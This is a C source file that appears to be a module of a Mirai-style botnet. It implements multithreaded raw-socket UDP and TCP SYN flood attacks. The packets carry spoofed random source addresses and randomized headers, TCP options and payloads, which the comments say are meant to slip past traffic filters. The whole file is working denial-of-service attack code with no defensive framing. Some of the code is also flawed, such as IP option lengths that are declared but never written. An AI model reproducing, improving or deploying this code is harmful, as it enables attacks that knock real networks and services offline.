#define _GNU_SOURCE

#ifdef DEBUG
#include <stdio.h>
#endif
#include <stdlib.h>
#include <unistd.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <linux/ip.h>
#include <linux/udp.h>
#include <errno.h>
#include <fcntl.h>
#include <string.h>
#include <pthread.h>

#include "includes.h"
#include "attack.h"
#include "checksum.h"
#include "rand.h"
#include "util.h"

#define MAX_THREADS_BYPASS 512
#define BYPASS_PAYLOAD_SIZE 4096

/* Forward declarations for TCP bypass */
struct tcp_bypass_args;
static void *tcp_bypass_thread_worker(void *arg);

/* Bypass packet structure with IP/UDP options */
struct bypass_udp_pkt {
    struct iphdr ip;
    struct udphdr udp;
    char payload[BYPASS_PAYLOAD_SIZE];
} __attribute__((packed));

/* Bypass thread data */
struct bypass_thread_data {
    int fd;
    struct sockaddr_in target;
    uint32_t src_ip;
    uint16_t sport;
    uint16_t dport;
    uint16_t payload_size;
    uint8_t tos;
    uint8_t ttl;
};

/* Generate random payload with pattern bypass */
static void generate_bypass_payload(char *buf, uint16_t len, uint32_t seed)
{
    uint16_t i;
    uint32_t rng = seed;
    
    /* Mix of random and pseudo-random patterns to bypass simple filters */
    for (i = 0; i < len; i++) {
        rng = ((rng * 1103515245) + 12345) & 0x7fffffff;
        buf[i] = (char)(rng % 256);
        
        /* Insert some printable chars to look like legitimate traffic */
        if (i % 47 == 0) buf[i] = 'A' + (rng % 26);
        if (i % 53 == 0) buf[i] = '0' + (rng % 10);
    }
}

/* Calculate IP options length for bypass */
static uint8_t get_random_ip_opts_len(void)
{
    /* Random IP options: 0, 4, or 8 bytes (must be multiple of 4) */
    uint8_t opts[] = {0, 4, 4, 8, 8, 8};
    return opts[rand_next() % 6];
}

/* UDP bypass flood thread with randomized everything */
static void *udp_bypass_thread(void *arg)
{
    struct bypass_thread_data *data = (struct bypass_thread_data *)arg;
    struct bypass_udp_pkt pkt;
    uint32_t pkt_seq = 0;
    
    while (TRUE) {
        uint8_t ip_opts_len = get_random_ip_opts_len();
        uint16_t total_len = sizeof(struct iphdr) + ip_opts_len + 
                            sizeof(struct udphdr) + data->payload_size;
        
        /* Clear and setup IP header with randomization */
        memset(&pkt, 0, sizeof(pkt));
        
        pkt.ip.version = 4;
        pkt.ip.ihl = 5 + (ip_opts_len / 4);
        pkt.ip.tos = data->tos ? data->tos : (rand_next() & 0xFC); /* Randomize TOS */
        pkt.ip.tot_len = htons(total_len);
        pkt.ip.id = rand_next() & 0xFFFF; /* Random ID for each packet */
        pkt.ip.frag_off = htons(0x4000); /* Don't fragment */
        pkt.ip.ttl = data->ttl ? data->ttl : (64 + (rand_next() % 128)); /* Random TTL 64-192 */
        pkt.ip.protocol = IPPROTO_UDP;
        pkt.ip.saddr = data->src_ip ? data->src_ip : rand_next();
        pkt.ip.daddr = data->target.sin_addr.s_addr;
        
        /* IP checksum */
        pkt.ip.check = 0;
        pkt.ip.check = checksum_generic((uint16_t *)&pkt.ip, sizeof(struct iphdr) + ip_opts_len);
        
        /* UDP header with randomization */
        pkt.udp.source = data->sport ? htons(data->sport) : (rand_next() & 0xFFFF);
        pkt.udp.dest = data->dport ? htons(data->dport) : (rand_next() & 0xFFFF);
        pkt.udp.len = htons(sizeof(struct udphdr) + data->payload_size);
        
        /* Generate bypass payload */
        generate_bypass_payload(pkt.payload, data->payload_size, pkt_seq++);
        
        /* UDP checksum with pseudo-header */
        pkt.udp.check = 0;
        pkt.udp.check = checksum_tcpudp(&pkt.ip, (void *)&pkt.udp, 
                                         htons(sizeof(struct udphdr) + data->payload_size),
                                         sizeof(struct udphdr) + data->payload_size);
        
        /* Send raw packet */
        sendto(data->fd, &pkt, total_len, MSG_NOSIGNAL,
               (struct sockaddr *)&data->target, sizeof(struct sockaddr_in));
    }
    
    return NULL;
}

/* Advanced UDP bypass flood with maximum strength */
/* TCP bypass args struct - must be defined before use */
struct tcp_bypass_args {
    int fd;
    struct sockaddr_in target;
    uint32_t src_ip;
    uint16_t sport;
    uint16_t dport;
    uint8_t tos;
    uint8_t ttl;
    uint8_t *opts_template;
    uint8_t opts_len;
};

void attack_udp_bypass(uint8_t targs_len, struct attack_target *targs, 
                       uint8_t opts_len, struct attack_option *opts)
{
    int i, fd;
    uint8_t ip_tos = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_TOS, 0);
    uint8_t ip_ttl = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_TTL, 0);
    port_t sport = attack_get_opt_int(opts_len, opts, ATK_OPT_SPORT, 0xffff);
    port_t dport = attack_get_opt_int(opts_len, opts, ATK_OPT_DPORT, 0xffff);
    uint16_t data_len = attack_get_opt_int(opts_len, opts, ATK_OPT_PAYLOAD_SIZE, 1024);
    uint32_t source_ip = attack_get_opt_ip(opts_len, opts, ATK_OPT_SOURCE, LOCAL_ADDR);
    int threads = attack_get_opt_int(opts_len, opts, ATK_OPT_THREADS, MAX_THREADS_BYPASS);
    
    if (threads > MAX_THREADS_BYPASS) threads = MAX_THREADS_BYPASS;
    if (threads < 1) threads = MAX_THREADS_BYPASS;
    
    /* Create raw socket */
    if ((fd = socket(AF_INET, SOCK_RAW, IPPROTO_UDP)) == -1) {
#ifdef DEBUG
        printf("[udp_bypass] Failed to create raw socket\n");
#endif
        while (1) sleep(1);
        return;
    }
    
    i = 1;
    if (setsockopt(fd, IPPROTO_IP, IP_HDRINCL, &i, sizeof(int)) == -1) {
#ifdef DEBUG
        printf("[udp_bypass] Failed to set IP_HDRINCL\n");
#endif
        close(fd);
        while (1) sleep(1);
        return;
    }
    
    /* Set socket to non-blocking for max speed */
    fcntl(fd, F_SETFL, O_NONBLOCK | fcntl(fd, F_GETFL, 0));
    
    /* Launch threads for each target */
    for (i = 0; i < targs_len; i++) {
        pthread_t th[MAX_THREADS_BYPASS];
        struct bypass_thread_data td;
        
        td.fd = fd;
        td.target = targs[i].sock_addr;
        td.src_ip = source_ip;
        td.sport = sport;
        td.dport = dport;
        td.payload_size = data_len;
        td.tos = ip_tos;
        td.ttl = ip_ttl;
        
        int t;
        for (t = 0; t < threads; t++) {
            pthread_create(&th[t], NULL, udp_bypass_thread, &td);
        }
        
        for (t = 0; t < threads; t++) {
            pthread_join(th[t], NULL);
        }
    }
    
    close(fd);
}

/* TCP SYN Bypass with advanced techniques */
void attack_tcp_syn_bypass(uint8_t targs_len, struct attack_target *targs,
                           uint8_t opts_len, struct attack_option *opts)
{
    int i, fd;
    uint8_t ip_tos = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_TOS, 0);
    uint8_t ip_ttl = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_TTL, 0);
    port_t sport = attack_get_opt_int(opts_len, opts, ATK_OPT_SPORT, 0xffff);
    port_t dport = attack_get_opt_int(opts_len, opts, ATK_OPT_DPORT, 0xffff);
    uint32_t source_ip = attack_get_opt_ip(opts_len, opts, ATK_OPT_SOURCE, LOCAL_ADDR);
    int threads = attack_get_opt_int(opts_len, opts, ATK_OPT_THREADS, MAX_THREADS_BYPASS);
    
    if (threads > MAX_THREADS_BYPASS) threads = MAX_THREADS_BYPASS;
    
    if ((fd = socket(AF_INET, SOCK_RAW, IPPROTO_TCP)) == -1) {
        while (1) sleep(1);
        return;
    }
    
    i = 1;
    if (setsockopt(fd, IPPROTO_IP, IP_HDRINCL, &i, sizeof(int)) == -1) {
        close(fd);
        while (1) sleep(1);
        return;
    }
    
    fcntl(fd, F_SETFL, O_NONBLOCK | fcntl(fd, F_GETFL, 0));
    
    /* Common TCP options templates for bypass */
    uint8_t tcp_opts[][20] = {
        {2, 4, 5, 0xb4, 1, 1, 4, 2, 8, 0xa, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0}, /* MSS + NOP + WSS + TS */
        {2, 4, 5, 0x50, 4, 2, 8, 0xa, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0}, /* MSS + SACK + TS */
        {1, 1, 1, 1, 2, 4, 5, 0x78, 1, 3, 3, 6, 8, 0xa, 0, 0, 0, 0, 0, 0}, /* NOPs + MSS + WSS + TS */
    };
    
    for (i = 0; i < targs_len; i++) {
        pthread_t th[MAX_THREADS_BYPASS];
        int t;
        
        for (t = 0; t < threads; t++) {
            pthread_create(&th[t], NULL, tcp_bypass_thread_worker, 
                         &(struct tcp_bypass_args){
                             .fd = fd,
                             .target = targs[i].sock_addr,
                             .src_ip = source_ip,
                             .sport = sport,
                             .dport = dport,
                             .tos = ip_tos,
                             .ttl = ip_ttl,
                             .opts_template = tcp_opts[rand_next() % 3],
                             .opts_len = 20
                         });
        }
        
        for (t = 0; t < threads; t++) {
            pthread_join(th[t], NULL);
        }
    }
    
    close(fd);
}

static void *tcp_bypass_thread_worker(void *arg)
{
    struct tcp_bypass_args *a = (struct tcp_bypass_args *)arg;
    char pkt[128];
    struct iphdr *iph = (struct iphdr *)pkt;
    struct tcphdr *tcph = (struct tcphdr *)(iph + 1);
    uint8_t *opts = (uint8_t *)(tcph + 1);
    
    while (TRUE) {
        /* Setup IP header with bypass randomization */
        iph->version = 4;
        iph->ihl = 5 + (a->opts_len / 4);
        iph->tos = a->tos ? a->tos : (rand_next() & 0xFC);
        iph->tot_len = htons(sizeof(struct iphdr) + a->opts_len + sizeof(struct tcphdr));
        iph->id = rand_next() & 0xFFFF;
        iph->frag_off = htons(0x4000);
        iph->ttl = a->ttl ? a->ttl : (64 + (rand_next() % 128));
        iph->protocol = IPPROTO_TCP;
        iph->saddr = a->src_ip ? a->src_ip : rand_next();
        iph->daddr = a->target.sin_addr.s_addr;
        
        /* TCP header with SYN and random window */
        tcph->source = a->sport ? htons(a->sport) : (rand_next() & 0xFFFF);
        tcph->dest = a->dport ? htons(a->dport) : (rand_next() & 0xFFFF);
        tcph->seq = rand_next();
        tcph->ack_seq = 0;
        tcph->doff = 5 + (a->opts_len / 4);
        tcph->fin = 0;
        tcph->syn = 1;
        tcph->rst = 0;
        tcph->psh = 0;
        tcph->ack = 0;
        tcph->urg = 0;
        tcph->window = htons(65535); /* Max window for amplification */
        tcph->urg_ptr = 0;
        
        /* Copy and randomize TCP options */
        memcpy(opts, a->opts_template, a->opts_len);
        /* Randomize timestamp */
        uint32_t *ts = (uint32_t *)(opts + a->opts_len - 8);
        *ts = rand_next();
        
        /* Calculate checksums */
        iph->check = 0;
        iph->check = checksum_generic((uint16_t *)iph, sizeof(struct iphdr) + a->opts_len);
        
        tcph->check = 0;
        tcph->check = checksum_tcpudp(iph, (void *)tcph, 
                                       htons(sizeof(struct tcphdr) + a->opts_len),
                                       sizeof(struct tcphdr) + a->opts_len);
        
        sendto(a->fd, pkt, sizeof(struct iphdr) + a->opts_len + sizeof(struct tcphdr),
               MSG_NOSIGNAL, (struct sockaddr *)&a->target, sizeof(struct sockaddr_in));
    }
    
    return NULL;
}
